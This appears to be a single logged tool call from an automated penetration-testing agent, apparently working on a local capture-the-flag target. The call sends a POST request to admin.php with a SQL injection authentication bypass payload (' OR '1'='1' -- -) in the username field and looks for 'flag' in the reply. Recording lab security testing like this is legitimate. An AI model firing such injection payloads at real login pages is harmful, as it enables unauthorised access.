# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check response for admin/flag keywords","directly_call_identifier":"sqli_auth_bypass_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"flag","method":"POST","post-params":"username=' OR '1'='1' -- -\u0026password=test","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32842/admin.php"},"next_movements":[{"content":"执行用户名字段SQL注入认证绕过测试","id":"username_sqli_test","op":"doing"}]}
```

